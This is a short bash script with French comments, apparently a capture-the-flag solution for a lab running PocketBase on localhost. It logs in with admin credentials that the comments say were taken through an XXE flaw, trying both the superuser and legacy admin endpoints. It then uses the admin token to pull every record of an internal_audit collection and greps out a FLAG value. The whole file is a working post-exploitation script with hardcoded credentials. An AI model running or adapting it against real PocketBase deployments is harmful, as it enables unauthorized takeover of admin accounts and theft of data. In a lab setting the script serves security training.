#!/usr/bin/env bash

PB="http://localhost:8090"

#Credentials admin PocketBase recuperes via la XXE (/internal/config)
EMAIL="admin@42network.local"
PASS="Darkly42Admin!"

#Authentification admin -> on recupere un token
#(PocketBase recent = collection _superusers ; ancien = admins : on essaie les deux)
TOKEN=$(curl -s -X POST "$PB/api/collections/_superusers/auth-with-password" \
  -H "Content-Type: application/json" \
  --data "{\"identity\":\"$EMAIL\",\"password\":\"$PASS\"}" \
  | grep -oE '"token":"[^"]+"' | cut -d'"' -f4)

if [ -z "$TOKEN" ]; then
  TOKEN=$(curl -s -X POST "$PB/api/admins/auth-with-password" \
    -H "Content-Type: application/json" \
    --data "{\"identity\":\"$EMAIL\",\"password\":\"$PASS\"}" \
    | grep -oE '"token":"[^"]+"' | cut -d'"' -f4)
fi

if [ -z "$TOKEN" ]; then
  echo "Echec de l'authentification admin PocketBase" >&2
  exit 1
fi

#Avec le token admin, on lit la collection internal_audit (acces total a la base)
curl -s "$PB/api/collections/internal_audit/records" \
  -H "Authorization: $TOKEN" -o reponse.json

#Le flag est dans le champ "note" d'un enregistrement
echo
echo "Flag :"
grep -oE "FLAG\{[^}]+\}" reponse.json
